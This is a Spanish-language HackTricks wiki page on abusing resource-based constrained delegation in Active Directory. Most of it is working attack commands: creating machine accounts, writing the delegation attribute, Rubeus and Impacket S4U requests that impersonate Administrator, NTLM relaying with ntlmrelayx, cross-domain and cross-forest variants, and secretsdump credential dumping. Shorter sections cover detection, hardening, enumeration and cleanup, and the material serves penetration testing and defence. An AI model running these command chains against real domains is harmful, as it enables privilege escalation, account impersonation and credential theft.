# <span class="translation-source-anchor" id="resource-based-constrained-delegation"></span>Delegación restringida basada en recursos

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basics-of-resource-based-constrained-delegation"></span>Conceptos básicos de la delegación restringida basada en recursos

La delegación restringida basada en recursos (RBCD) es similar a la [delegación restringida](constrained-delegation.md), pero la dirección de confianza está invertida. La delegación restringida tradicional registra a qué servicios puede delegar una entidad de seguridad; RBCD registra en el **recurso de destino** qué entidades de seguridad pueden suplantar a usuarios para acceder a él.<sup>[[12]](#references)</sup>

El atributo _**msDS-AllowedToActOnBehalfOfOtherIdentity**_ del objeto de destino contiene un descriptor de seguridad que identifica a las entidades de seguridad autorizadas a actuar en nombre de otras identidades para acceder a ese recurso.

Otra diferencia importante es que una entidad de seguridad con suficientes **permisos de escritura sobre una cuenta de equipo** (`GenericAll`, `GenericWrite`, `WriteDacl`, `WriteProperty` y derechos similares) puede tener la capacidad de establecer _**msDS-AllowedToActOnBehalfOfOtherIdentity**_. La configuración de la delegación restringida tradicional normalmente requiere un acceso administrativo más privilegiado.<sup>[[1]](#references)</sup>

Más concretamente, para cambiar la configuración clásica de delegación restringida normalmente se requiere `SeEnableDelegationPrivilege` en un controlador de dominio, un derecho que suelen tener administradores con privilegios elevados. RBCD traslada la decisión al descriptor de seguridad del objeto de destino, por lo que el acceso de escritura a la propiedad pertinente del objeto de equipo puede ser suficiente sin ese derecho de usuario.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="new-concepts"></span>Nuevos conceptos

La marca **`TrustedToAuthForDelegation`** de `userAccountControl` suele describirse como un requisito previo para **S4U2Self**, pero eso no es del todo cierto.\
Una entidad de servicio con un SPN puede solicitar S4U2Self sin la marca. Con `TrustedToAuthForDelegation`, el ticket de servicio devuelto es **reenviable**; sin ella, el ticket normalmente **no es reenviable**.<sup>[[5]](#references)</sup>

La delegación restringida tradicional rechaza un **TGS no reenviable** en el paso S4U2Proxy. RBCD puede aceptar ese ticket S4U2Self cuando el descriptor de seguridad del destino autoriza al servicio solicitante.<sup>[[1]](#references)[[2]](#references)[[16]](#references)</sup>

### <span class="translation-source-anchor" id="attack-structure"></span>Estructura del ataque

> Si tienes **privilegios equivalentes a los de escritura** sobre una **cuenta de equipo**, podrías obtener acceso privilegiado a ese equipo.

Supongamos que el atacante ya tiene **privilegios equivalentes a los de escritura sobre el objeto de equipo víctima**.

1. El atacante **compromete** una cuenta con un **SPN** o **crea una** («Servicio A»). De forma predeterminada, un usuario de dominio autenticado puede crear hasta 10 objetos de equipo, según lo controla **_MachineAccountQuota_**; un objeto de equipo proporciona automáticamente SPN utilizables.
2. El atacante **abusa de su privilegio WRITE** sobre el equipo víctima (Servicio B) para configurar la **delegación restringida basada en recursos y permitir que Servicio A suplante a cualquier usuario** en ese equipo víctima (Servicio B).
3. El atacante usa Rubeus para realizar un **ataque S4U completo** (S4U2Self y S4U2Proxy) desde Servicio A a Servicio B para un usuario **con acceso privilegiado a Servicio B**.
   1. S4U2Self (desde la cuenta SPN comprometida o creada): solicitar un **TGS que represente al Administrador para Servicio A** (no reenviable).
   2. S4U2Proxy: usar ese **TGS no reenviable** para solicitar un ticket de servicio que represente al **Administrador** para el **equipo víctima**.
   3. El ticket no reenviable puede funcionar igualmente en este flujo RBCD porque Servicio A está autorizado en el descriptor de seguridad del recurso de destino.
4. El atacante puede **usar pass-the-ticket** e **suplantar** al usuario para obtener **acceso a ServiceB de la víctima**.<sup>[[1]](#references)</sup>

`MachineAccountQuota=0` cierra la vía predeterminada para crear equipos, pero no elimina los permisos de escritura sobre el objeto del equipo de destino ni el control de una cuenta existente. A veces, se puede usar un usuario ordinario bajo control y sin un SPN como principal que delega mediante el [método U2U sin SPN](#spn-less-cross-domain--cross-forest-rbcd), incluso dentro de un mismo dominio. Esa vía sigue requiriendo un permiso efectivo de escritura RBCD, el control de las credenciales del usuario que delega, una identidad suplantada que permita la delegación, un comportamiento compatible de cifrado Kerberos y un cambio de hash NT que interrumpa la cuenta. Trata estos elementos como requisitos previos independientes; que el atributo RBCD esté vacío o que la cuota sea cero no demuestra, por sí solo, ni que el ataque vaya a funcionar ni que el entorno sea seguro.

Un descriptor RBCD existente también puede incluir un **grupo** en lugar de directamente el equipo que delega. Si controlas una cuenta de equipo que tiene un SPN y puedes añadirla a ese grupo, la nueva pertenencia podría proporcionar la vía de delegación sin modificar el atributo RBCD del equipo de destino. Antes de concluir que la vía funciona, comprueba la ACL efectiva del grupo para escribir en la pertenencia (incluidas las ACE de denegación), la pertenencia a grupos anidados y la actualización del token, el SID del principal de confianza del descriptor, las restricciones de delegación de la cuenta suplantada y el SPN del servicio de destino.

Para comprobar el _**MachineAccountQuota**_ del dominio, puedes usar:

```bash
Get-DomainObject -Identity "dc=domain,dc=local" -Domain domain.local | select MachineAccountQuota
```

## <span class="translation-source-anchor" id="attack"></span>Ataque

### <span class="translation-source-anchor" id="creating-a-computer-object"></span>Crear un objeto de equipo

Puedes crear un objeto de equipo en el dominio usando **[powermad](https://github.com/Kevin-Robertson/Powermad):**<sup>[[3]](#references)[[4]](#references)</sup>

```bash
import-module powermad
New-MachineAccount -MachineAccount SERVICEA -Password $(ConvertTo-SecureString '123456' -AsPlainText -Force) -Verbose

# Check if created
Get-DomainComputer SERVICEA
```

### <span class="translation-source-anchor" id="configuring-resource-based-constrained-delegation"></span>Configurar la delegación restringida basada en recursos

**Usando el módulo de PowerShell de Active Directory**<sup>[[4]](#references)</sup>

```bash
Set-ADComputer $targetComputer -PrincipalsAllowedToDelegateToAccount SERVICEA$ #Assign delegation privileges
Get-ADComputer $targetComputer -Properties PrincipalsAllowedToDelegateToAccount #Check that it worked
```

**Usando powerview**<sup>[[3]](#references)</sup>

```bash
$ComputerSid = Get-DomainComputer FAKECOMPUTER -Properties objectsid | Select -Expand objectsid
$SD = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$ComputerSid)"
$SDBytes = New-Object byte[] ($SD.BinaryLength)
$SD.GetBinaryForm($SDBytes, 0)
Get-DomainComputer $targetComputer | Set-DomainObject -Set @{'msds-allowedtoactonbehalfofotheridentity'=$SDBytes}

#Check that it worked
Get-DomainComputer $targetComputer -Properties 'msds-allowedtoactonbehalfofotheridentity'

msds-allowedtoactonbehalfofotheridentity
----------------------------------------
{1, 0, 4, 128...}
```

### <span class="translation-source-anchor" id="performing-a-complete-s4u-attack-windowsrubeus"></span>Realizar un ataque S4U completo (Windows/Rubeus)

En primer lugar, creamos el nuevo objeto de equipo con la contraseña `123456`, así que necesitamos el hash de esa contraseña:<sup>[[3]](#references)[[4]](#references)</sup>

```bash
.\Rubeus.exe hash /password:123456 /user:FAKECOMPUTER$ /domain:domain.local
```

Esto imprimirá los hashes RC4 y AES de esa cuenta.\
Ahora, se puede ejecutar el ataque:<sup>[[3]](#references)[[4]](#references)</sup>

```bash
rubeus.exe s4u /user:FAKECOMPUTER$ /aes256:<aes256 hash> /aes128:<aes128 hash> /rc4:<rc4 hash> /impersonateuser:administrator /msdsspn:cifs/victim.domain.local /domain:domain.local /ptt
```

Puedes generar más tickets para más servicios con una sola solicitud usando el parámetro `/altservice` de Rubeus:

```bash
rubeus.exe s4u /user:FAKECOMPUTER$ /aes256:<AES 256 hash> /impersonateuser:administrator /msdsspn:cifs/victim.domain.local /altservice:krbtgt,cifs,host,http,winrm,RPCSS,wsman,ldap /domain:domain.local /ptt
```

> [!CAUTION]
> Los usuarios pueden tener marcada la opción **«La cuenta es confidencial y no se puede delegar».** Si esa opción está habilitada, no se puede suplantar la cuenta mediante este flujo de delegación. BloodHound muestra esta propiedad durante el análisis.

### <span class="translation-source-anchor" id="linux-tooling-end-to-end-rbcd-with-impacket-2024"></span>Herramientas para Linux: RBCD de extremo a extremo con Impacket (2024 o posterior)

Si trabajas desde Linux, puedes llevar a cabo toda la cadena RBCD con las herramientas oficiales de Impacket:<sup>[[6]](#references)[[7]](#references)</sup>

```bash
# 1) Create attacker-controlled machine account (respects MachineAccountQuota)
impacket-addcomputer -computer-name 'FAKE01$' -computer-pass 'P@ss123' -dc-ip 192.168.56.10 'domain.local/jdoe:Summer2025!'

# 2) Grant RBCD on the target computer to FAKE01$
#    -action write appends/sets the security descriptor for msDS-AllowedToActOnBehalfOfOtherIdentity
impacket-rbcd -delegate-to 'VICTIM$' -delegate-from 'FAKE01$' -dc-ip 192.168.56.10 -action write 'domain.local/jdoe:Summer2025!'

# 3) Request an impersonation ticket (S4U2Self+S4U2Proxy) for a privileged user against the victim service
impacket-getST -spn cifs/victim.domain.local -impersonate Administrator -dc-ip 192.168.56.10 'domain.local/FAKE01$:P@ss123'

# 4) Use the ticket (ccache) against the target service
export KRB5CCNAME=$(pwd)/Administrator.ccache
# Example: dump local secrets via Kerberos (no NTLM)
impacket-secretsdump -k -no-pass Administrator@victim.domain.local
```

Notas
- Si se exige la firma LDAP/LDAPS, usa `impacket-rbcd -use-ldaps ...`.
- Prefiere las claves AES; muchos dominios modernos restringen RC4. Tanto Impacket como Rubeus admiten flujos que solo usan AES.
- Impacket puede reescribir el `sname` («AnySPN») para algunas herramientas, pero obtén el SPN correcto siempre que sea posible (p. ej., CIFS/LDAP/HTTP/HOST/MSSQLSvc).

### <span class="translation-source-anchor" id="reflective-rbcd-for-an-spn-less-kerberos-only-delegator"></span>RBCD reflectiva para un delegador Kerberos-only sin SPN

Un usuario comprometido con **`msDS-AllowedToDelegateTo` pero sin SPN ni `TrustedToAuthForDelegation`** no puede generar el ticket de evidencia reenviable necesario para [delegación restringida solo con Kerberos](constrained-delegation.md#protocol-transition-vs-kerberos-only-constrained-delegation) con S4U2Self ordinario.<sup>[[1]](#references)[[18]](#references)</sup> Si ese usuario puede escribir RBCD en su **propio** objeto de AD, una cuenta controlada por el atacante y con SPN puede delegar primero *al usuario* .<sup>[[1]](#references)[[18]](#references)</sup> Este salto RBCD genera un ticket reenviable para el usuario suplantado hacia la cuenta sin SPN, que sirve como evidencia para un segundo S4U2Proxy a un SPN de la lista de permitidos de delegación clásica de la cuenta comprometida.<sup>[[18]](#references)[[19]](#references)</sup>

Para el primer salto sin SPN, la solicitud S4U2Proxy de la cuenta auxiliar debe usar **U2U**: `enc-tkt-in-skey` hace que el KDC cifre el ticket con la clave de sesión TGT del delegador, en vez de buscar una clave SPN.<sup>[[18]](#references)[[19]](#references)</sup> El KDC también necesita el bit RBCD en `PA-PAC-OPTIONS`, el TGT del delegador y el ticket de evidencia S4U2Self.<sup>[[18]](#references)[[20]](#references)</sup> La bifurcación de `getST.py` de Impacket del autor agrega `-nospn` y `-tgt` para esta solicitud; la compatibilidad con `-nospn`/`-tgt` está en la PR #2324 de Impacket upstream, así que usa la bifurcación enlazada en vez de asumir que la versión estándar de `getST.py` admite ese paso.<sup>[[18]](#references)[[20]](#references)</sup>

Este ejemplo supone que `svc_web` está comprometida, puede modificar su propio atributo RBCD y tiene permiso para delegar a `host/dc01.corp.local`. También supone que se puede crear una cuenta auxiliar con SPN, que se permite RC4 y que se puede delegar al `Administrator` seleccionado. Solicita un **TGT RC4** con el hash NT de la cuenta comprometida. Ejecuta el **primer** `getST.py` de la bifurcación del autor; inspecciona la salida de `describeTicket.py` y sustituye abajo la **clave de sesión del TGT RC4** que muestra. El último `getST.py` puede ser la versión estándar de Impacket. Realiza la solicitud del TGT **antes** de cambiar el hash NT; ese cambio interrumpe el servicio de la cuenta hasta que se restablezca su contraseña.<sup>[[17]](#references)[[18]](#references)[[19]](#references)[[20]](#references)</sup>

```bash
pypykatz crypto nt 'OldPass!'
getTGT.py -hashes ':<CURRENT_NT_HASH>' 'corp.local/svc_web' -dc-ip 10.0.0.10
describeTicket.py svc_web.ccache
addcomputer.py -computer-name 'HELPER$' -computer-pass 'HelperPass!' -dc-ip 10.0.0.10 'corp.local/svc_web:OldPass!'
rbcd.py -delegate-from 'HELPER$' -delegate-to svc_web -action write -dc-ip 10.0.0.10 'corp.local/svc_web:OldPass!'
changepasswd.py 'corp.local/svc_web:OldPass!@10.0.0.10' -newhashes ':<RC4_TGT_SESSION_KEY>'
python3 ./getST.py -u2u -impersonate Administrator -nospn svc_web -tgt svc_web.ccache -dc-ip 10.0.0.10 'corp.local/HELPER$:HelperPass!'
KRB5CCNAME=svc_web.ccache impacket-getST -impersonate Administrator -spn host/dc01.corp.local -additional-ticket 'Administrator@svc_web@CORP.LOCAL.ccache' -k -no-pass -dc-ip 10.0.0.10 'corp.local/svc_web'
```

A diferencia de la [ruta RBCD sin SPN que aparece abajo](#spn-less-cross-domain--cross-forest-rbcd), esta cadena usa la cuenta sin SPN como **destino RBCD y luego como delegador de KCD clásica**. Aun así, se necesita otra cuenta controlada con un SPN. Si `MachineAccountQuota=0`, se puede usar en su lugar una cuenta con SPN que ya esté controlada; una cuota cero por sí sola no impide esta ruta.<sup>[[18]](#references)[[19]](#references)</sup>

## <span class="translation-source-anchor" id="cross-domain--cross-forest-rbcd"></span>RBCD entre dominios y entre bosques

Si la **entidad delegadora** que controlas pertenece a un **dominio distinto** (o incluso a un **bosque distinto**) del **equipo de recursos**, el abuso sigue siendo **RBCD**, pero el flujo de tickets ya no es el habitual `S4U2Self -> S4U2Proxy` de un único dominio.

### <span class="translation-source-anchor" id="cross-domain-rbcd-configure-the-foreign-principal-by-sid"></span>RBCD entre dominios: configura la entidad externa mediante su SID

Al establecer `msDS-AllowedToActOnBehalfOfOtherIdentity` desde un **dominio distinto**, es posible que la máquina o el usuario externo **no se pueda resolver por nombre** en LDAP del dominio de destino. En ese caso, configura la entrada de delegación usando el **SID** de la entidad externa en lugar de su sAMAccountName/UPN.

Esto es especialmente relevante al retransmitir NTLM a LDAP con `ntlmrelayx.py`:<sup>[[9]](#references)</sup>

```bash
sudo ntlmrelayx.py -smb2support -t ldap://192.168.90.217 \
  --no-dump --no-da --no-validate-privs \
  --delegate-access \
  --escalate-user S-1-5-21-3104832133-133926542-3798009529-1106 \
  --sid
```

Notes:
- `--sid` indica a `ntlmrelayx.py` que trate `--escalate-user` como un SID, lo cual es necesario cuando la cuenta que delega pertenece a un dominio distinto del dominio de destino.
- Aunque la herramienta muestre `User not found in LDAP`, la escritura de la delegación puede completarse correctamente porque el descriptor de seguridad almacena directamente el SID externo.

### <span class="translation-source-anchor" id="cross-domain-rbcd-cross-realm-s4u-sequence"></span>RBCD entre dominios: secuencia S4U entre reinos

Una vez que el principal externo está en `msDS-AllowedToActOnBehalfOfOtherIdentity`, el flujo entre dominios que funciona es:<sup>[[9]](#references)[[13]](#references)</sup>

1. Obtener un **TGT** para el principal que delega desde su propio dominio.
2. Solicitar un **TGT de referencia** para `krbtgt/<target-domain>`.
3. Solicitar una **referencia S4U2Self entre reinos** para el usuario suplantado en el DC del dominio de destino.
4. Solicitar el ticket **S4U2Self** propiamente dicho para ese usuario, de vuelta en el dominio que delega.
5. Realizar **S4U2Proxy** en el dominio que delega para obtener un ticket de referencia para el dominio de destino.
6. Realizar el **S4U2Proxy** final en el DC del dominio de destino para obtener el ticket de servicio de `cifs/host.target`, `host/host.target`, etc.

Por eso, las herramientas estándar de Linux suelen fallar con RBCD entre dominios:<sup>[[9]](#references)</sup>
- es posible que el **realm** de la solicitud deba ser distinto del realm del TGT utilizado en el `TGS-REQ`
- la cadena necesita **pasos S4U2Proxy independientes**, no solo `S4U2Self` ni `S4U2Self` seguido inmediatamente de un único `S4U2Proxy`

### <span class="translation-source-anchor" id="cross-domain-rbcd-from-linux"></span>RBCD entre dominios desde Linux

Synacktiv publicó una implementación de Impacket `getST.py` que reproduce desde Linux la secuencia entre reinos mediante la gestión explícita de los dos KDC:<sup>[[9]](#references)[[11]](#references)</sup>

```bash
python3 ./getST.py dev.asgard.local/rbcd_test\$:R[...]5 -k \
  -dc-ip 192.168.90.131 \
  -targetdc 192.168.90.217 \
  -targetdomain asgard.local \
  -impersonate thor_adm \
  -spn cifs/workstation.asgard.local

KRB5CCNAME=thor_adm@cifs_workstation.asgard.local@ASGARD.LOCAL.ccache \
  ./smbclient.py "asgard.local/thor_adm@workstation.asgard.local" \
  -k -no-pass -dc-ip 192.168.90.217
```

En la práctica, los nuevos argumentos son:
- `-dc-ip`: DC del dominio que **delega**
- `-targetdomain`: dominio del **equipo de recursos**
- `-targetdc`: DC del dominio de **recursos**

### <span class="translation-source-anchor" id="cross-forest-rbcd-limitations"></span>Limitaciones de RBCD entre bosques

RBCD entre bosques tiene una limitación importante: **el usuario suplantado debe pertenecer al mismo bosque que el principal que delega**. En otras palabras, si la cuenta de equipo que controlas está en `valhalla.local` y el recurso de destino está en `asgard.local`, por lo general **no puedes** suplantar a usuarios arbitrarios de `asgard.local` para acceder a ese recurso mediante RBCD.<sup>[[9]](#references)</sup>

Aun así, se puede explotar cuando:
- el usuario del **bosque que delega** es **administrador local** (o tiene otros privilegios) en el host del recurso del otro bosque
- una confianza permite la ruta de autenticación necesaria y el SID externo se acepta en el descriptor de seguridad del equipo de destino

### <span class="translation-source-anchor" id="cross-forest-rbcd-protocol-quirks"></span>Particularidades del protocolo RBCD entre bosques

La RBCD entre bosques no es simplemente «entre dominios más una confianza». El flujo observado incluye dos particularidades que las herramientas habituales históricamente no detectan:<sup>[[9]](#references)</sup>

1. Una solicitud **S4U2Proxy** adicional que establece **`PA-PAC-OPTIONS=branch-aware`**
2. Un ticket de servicio final que puede devolverse mediante **RC4** aunque se hayan solicitado otros tipos de cifrado

El flujo práctico es:

1. Obtener un TGT para la entidad delegante en el bosque A.
2. Solicitar **S4U2Self** para el usuario suplantado en el bosque A.
3. Solicitar **S4U2Proxy** en el bosque A para obtener un TGT de referencia para el bosque B.
4. Enviar una segunda solicitud **S4U2Proxy** en el bosque A **sin** el ticket S4U2Self como ticket adicional, pero con `branch-aware` habilitado, para obtener otro TGT de referencia para el bosque B.
5. Solicitar opcionalmente un ticket de servicio normal en el bosque B para la entidad delegante (este ticket no es necesario para el abuso final).
6. Usar los tickets de referencia de los pasos 3 y 4 para solicitar el ticket **S4U2Proxy** final en el bosque B para el usuario del bosque A suplantado, dirigido al SPN de destino.

### <span class="translation-source-anchor" id="cross-forest-rbcd-from-linux"></span>RBCD entre bosques desde Linux

La misma rama de Impacket de Synacktiv añade un modificador `-forest` para esta lógica:<sup>[[9]](#references)[[11]](#references)</sup>

```bash
python3 ./getST.py -spn 'cifs/workstation.asgard.local' \
  -impersonate 'v_thor' \
  -dc-ip VALHALLA.local \
  valhalla.local/'desktop$' \
  -targetdc ASGARD.local \
  -targetdomain asgard.local \
  -aesKey 4[...]f \
  -forest
```

### <span class="translation-source-anchor" id="recursive-multi-domain-rbcd-3-domains"></span>RBCD recursiva en varios dominios (3 o más dominios)

En los **bosques con varios dominios**, tanto **S4U2Self** como **S4U2Proxy** pueden ser **recursivos** , en vez de detenerse tras una sola referencia:

- **S4U2Self recursivo**: la primera solicitud `S4U2Self` se envía al **dominio del usuario suplantado**; los saltos intermedios entre dominios principales y secundarios se recorren mediante referencias normales `TGS-REQ` para `krbtgt/<REALM>`, y el **`S4U2Self` final** se envía en el **dominio propio de la entidad delegante**.
- Esto significa que **basta con tener un TGT** de una cuenta de equipo para suplantar a un **administrador de otro dominio del mismo bosque** y solicitar `cifs/host`, `host/host`, `wsman/host`, etc.
- **S4U2Proxy recursivo** sigue la cadena de confianza del mismo modo: los saltos intermedios reutilizan el ticket anterior como TGT mientras solicitan la siguiente referencia `krbtgt/<REALM>`, y solo el último salto devuelve el ticket de servicio final.<sup>[[10]](#references)</sup>

Un ejemplo práctico en el mismo bosque es:

```bash
KRB5CCNAME=MIN-FRPERSO-01\$.ccache getST.py 'minus.sub.frperso.local/MIN-FRPERSO-01$' -k -no-pass \
  -impersonate Administrator@frperso.local -self \
  -altservice cifs/min-frperso-01.minus.sub.frperso.local

KRB5CCNAME=Administrator@frperso.local@cifs_min-frperso-01.minus.sub.frperso.local@MINUS.SUB.FRPERSO.LOCAL.ccache \
  smbclient.py frperso.local/Administrator@min-frperso-01.minus.sub.frperso.local -k -no-pass
```

### <span class="translation-source-anchor" id="spn-less-cross-domain--cross-forest-rbcd"></span>RBCD entre dominios o bosques sin SPN

Si la **entidad delegante es un usuario sin SPN**, la última solicitud recursiva `S4U2Self` falla con **`KDC_ERR_S_PRINCIPAL_UNKNOWN`**. La solución es **volver a intentar únicamente el último salto como `S4U2Self+U2U`**.<sup>[[10]](#references)</sup>

Versión breve de la cadena de abuso:

1. Autentíquese con el **hash NT** para que el KDC prefiera **RC4-HMAC (etype 23)**.
2. Solicite primero **`-self -u2u`** y mantenga ese ticket separado del paso de proxy posterior.
3. Extraiga la **clave de sesión del TGT** con `describeTicket.py`.
4. Reemplace el **hash NT** del usuario por esa **clave de sesión** usando `changepasswd.py -newhashes <session_key>`.
5. Vuelva a usar el ticket `S4U2Self+U2U` como **`-additional-ticket`** durante una solicitud **`-proxy`** independiente.

```bash
getST.py sub.frperso.local/Administrator -hashes ':<nthash>' \
  -impersonate Administrator@frperso.local -self -u2u
describeTicket.py Administrator.ccache
changepasswd.py sub.frperso.local/Administrator@sub-frperso-01.sub.frperso.local \
  -hashes ':<nthash>' -newhashes <tgt_session_key>
KRB5CCNAME=Administrator.ccache getST.py sub.frperso.local/Administrator -k -no-pass \
  -impersonate Administrator@frperso.local -proxy -proxydomain frpublic.local \
  -spn cifs/frpublic-01.frpublic.local -additional-ticket '<u2u_ticket.ccache>'
```

Advertencias operativas:

- Cuando el **primer salto de confianza ya conduce a otro bosque**, prefiera el algoritmo **con conocimiento de ramas** (`getST.py ... -forest`) para reproducir el comportamiento nativo de Windows. Si el bosque externo solo se alcanza **más adelante** en la cadena, el flujo recursivo sin conocimiento de ramas aún podría funcionar.<sup>[[9]](#references)</sup>
- En controladores de dominio **Windows Server 2022/2025** recientes, forzar RC4 puede fallar con **`KDC_ERR_ETYPE_NOSUPP`** debido a la obsolescencia de RC4; esto puede hacer que **RBCD sin SPN sea imposible** , aunque RBCD clásico con SPN siga funcionando con AES.<sup>[[15]](#references)</sup>
- Ejecute **`S4U2Self+U2U` antes de cambiar el hash o la contraseña del usuario**: `SamrChangePasswordUser` **no** vuelve a calcular las claves AES de Kerberos de la cuenta, por lo que cambiar la contraseña primero puede impedir las solicitudes de tickets posteriores.<sup>[[14]](#references)</sup>
- La cuenta suplantada aún debe permitir la **delegación**: **Usuarios protegidos** y las cuentas con **`NOT_DELEGATED`** / **«La cuenta es confidencial y no se puede delegar»** bloquean la cadena.

## <span class="translation-source-anchor" id="detection--hardening-notes"></span>Notas sobre detección y refuerzo de seguridad

- Las rutas RBCD entre dominios o bosques suelen crearse mediante **abuso de ACL** o **retransmisión a LDAP**. Aplique **firma LDAP** y **vinculación de canal LDAP** en los controladores de dominio para interrumpir las vías de configuración habituales.
- Audite quién puede escribir en `msDS-AllowedToActOnBehalfOfOtherIdentity` en los objetos de equipo y resuelva los SID almacenados, incluidos los **principales de seguridad externos**.
- En entornos con muchas relaciones de confianza, revise la **autenticación selectiva**, el **filtrado de SID** y si los usuarios de un bosque externo tienen derechos de **administrador local** en los hosts de recursos.

### <span class="translation-source-anchor" id="accessing"></span>Acceso a

La última línea de comandos ejecutará el **ataque S4U completo e inyectará el TGS** de Administrator en el host víctima, en la **memoria**.\
En este ejemplo, se solicitó un TGS para el servicio **CIFS** de Administrator, así que podrá acceder a **C$**:

```bash
ls \\victim.domain.local\C$
```

### <span class="translation-source-anchor" id="abuse-different-service-tickets"></span>Abusar de distintos tickets de servicio

Más información sobre los [**tickets de servicio disponibles aquí**](silver-ticket.md#available-services).

## <span class="translation-source-anchor" id="enumerating-auditing-and-cleanup"></span>Enumeración, auditoría y limpieza

### <span class="translation-source-anchor" id="enumerate-computers-with-rbcd-configured"></span>Enumerar los equipos con RBCD configurado

PowerShell (decodificación del SD para resolver los SID):

```powershell
# List all computers with msDS-AllowedToActOnBehalfOfOtherIdentity set and resolve principals
Import-Module ActiveDirectory
Get-ADComputer -Filter * -Properties msDS-AllowedToActOnBehalfOfOtherIdentity |
  Where-Object { $_."msDS-AllowedToActOnBehalfOfOtherIdentity" } |
  ForEach-Object {
    $raw = $_."msDS-AllowedToActOnBehalfOfOtherIdentity"
    $sd  = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList $raw, 0
    $sd.DiscretionaryAcl | ForEach-Object {
      $sid  = $_.SecurityIdentifier
      try { $name = $sid.Translate([System.Security.Principal.NTAccount]) } catch { $name = $sid.Value }
      [PSCustomObject]@{ Computer=$_.ObjectDN; Principal=$name; SID=$sid.Value; Rights=$_.AccessMask }
    }
  }
```

Impacket (leer o vaciar con un solo comando):

```bash
# Read who can delegate to VICTIM
impacket-rbcd -delegate-to 'VICTIM$' -action read 'domain.local/jdoe:Summer2025!'
```

### <span class="translation-source-anchor" id="cleanup--reset-rbcd"></span>Limpieza / restablecimiento de RBCD

- PowerShell (borrar el atributo):

```powershell
Set-ADComputer $targetComputer -Clear 'msDS-AllowedToActOnBehalfOfOtherIdentity'
# Or using the friendly property
Set-ADComputer $targetComputer -PrincipalsAllowedToDelegateToAccount $null
```

- Impacket:

```bash
# Remove a specific principal from the SD
impacket-rbcd -delegate-to 'VICTIM$' -delegate-from 'FAKE01$' -action remove 'domain.local/jdoe:Summer2025!'
# Or flush the whole list
impacket-rbcd -delegate-to 'VICTIM$' -action flush 'domain.local/jdoe:Summer2025!'
```

## <span class="translation-source-anchor" id="kerberos-errors"></span>Errores de Kerberos

- **`KDC_ERR_ETYPE_NOTSUPP`**: Esto significa que Kerberos está configurado para no usar DES ni RC4 y que solo estás proporcionando el hash RC4. Proporciona a Rubeus al menos el hash AES256 (o simplemente los hashes RC4, AES128 y AES256). Ejemplo: `[Rubeus.Program]::MainString("s4u /user:FAKECOMPUTER /aes256:CC648CF0F809EE1AA25C52E963AC0487E87AC32B1F71ACC5304C73BF566268DA /aes128:5FC3D06ED6E8EA2C9BB9CC301EA37AD4 /rc4:EF266C6B963C0BB683941032008AD47F /impersonateuser:Administrator /msdsspn:CIFS/M3DC.M3C.LOCAL /ptt".split())`
- **`KDC_ERR_S_PRINCIPAL_UNKNOWN`** durante `-self` para un usuario normal: es probable que el principal que delega **no tenga SPN**. Reintenta el **último salto** como **`S4U2Self+U2U`** en lugar de usar un `S4U2Self` normal.<sup>[[10]](#references)</sup>
- **`KDC_ERR_ETYPE_NOSUPP`** durante RBCD **sin SPN**: los DC recientes pueden rechazar la ruta **RC4-HMAC** forzada que requiere el truco de `S4U2Self+U2U` + sustitución de clave de sesión. Prueba en su lugar una ruta RBCD clásica **con SPN** usando AES.<sup>[[10]](#references)[[15]](#references)</sup>
- **`KRB_AP_ERR_SKEW`**: Esto significa que la hora del equipo actual difiere de la del DC y que Kerberos no está funcionando correctamente.
- **`preauth_failed`**: Esto significa que el nombre de usuario y los hashes proporcionados no permiten iniciar sesión. Puede que hayas olvidado incluir el carácter "$" en el nombre de usuario al generar los hashes (`.\Rubeus.exe hash /password:123456 /user:FAKECOMPUTER$ /domain:domain.local`)
- **`KDC_ERR_BADOPTION`** durante S4U2Proxy: Comprueba las restricciones de delegación de la cuenta suplantada, el indicador forwardable del ticket de evidencia y si KCD clásica o el descriptor RBCD del destino autorizan este salto. Este es un **error de la política de delegación del KDC**, no una prueba de si el servicio de destino está en ejecución ni de si el usuario tiene acceso a nivel de aplicación. Un SPN de destino no registrado normalmente produce **`KDC_ERR_S_PRINCIPAL_UNKNOWN`** en su lugar.<sup>[[21]](#references)[[22]](#references)</sup>

## <span class="translation-source-anchor" id="notes-relays-and-alternatives"></span>Notas, retransmisiones y alternativas

- También puedes escribir el SD de RBCD mediante AD Web Services (ADWS) si LDAP está filtrado. Consulta:


{{#ref}}
adws-enumeration.md
{{#endref}}

- Las cadenas de retransmisión de Kerberos suelen terminar en RBCD para obtener SYSTEM local en un solo paso. Consulta ejemplos prácticos de extremo a extremo:


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

- Si la firma de LDAP y el enlace de canal están **deshabilitados** y puedes crear una cuenta de equipo, herramientas como **KrbRelayUp** pueden retransmitir una autenticación Kerberos forzada a LDAP y establecer `msDS-AllowedToActOnBehalfOfOtherIdentity` para la cuenta de equipo en el objeto de equipo de destino, y suplantar inmediatamente a **Administrator** mediante S4U desde un equipo externo.<sup>[[8]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Menear al perro: abusar de la delegación restringida basada en recursos para atacar Active Directory](https://eladshamir.com/2019/01/28/Wagging-the-Dog.html)
- [2] [Otra palabra sobre la delegación – harmj0y](https://blog.harmj0y.net/redteaming/another-word-on-delegation/)
- [3] [Delegación restringida basada en recursos de Kerberos: apropiación del objeto de equipo](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/resource-based-constrained-delegation-ad-computer-object-take-over-and-privilged-code-execution#modifying-target-computers-ad-object)
- [4] [Netwrix – Abuso de la delegación restringida basada en recursos](https://netwrix.com/en/resources/blog/resource-based-constrained-delegation-abuse/)
- [5] [Kerberosity acabó con el dominio: una visión general ofensiva de Kerberos](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)
- [6] [Impacket rbcd.py (oficial)](https://github.com/fortra/impacket/blob/master/examples/rbcd.py)
- [7] [Guía rápida de Linux con sintaxis reciente](https://tldrbins.github.io/rbcd/)
- [8] [0xdf – HTB Bruno (firma LDAP desactivada → retransmisión Kerberos a RBCD)](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
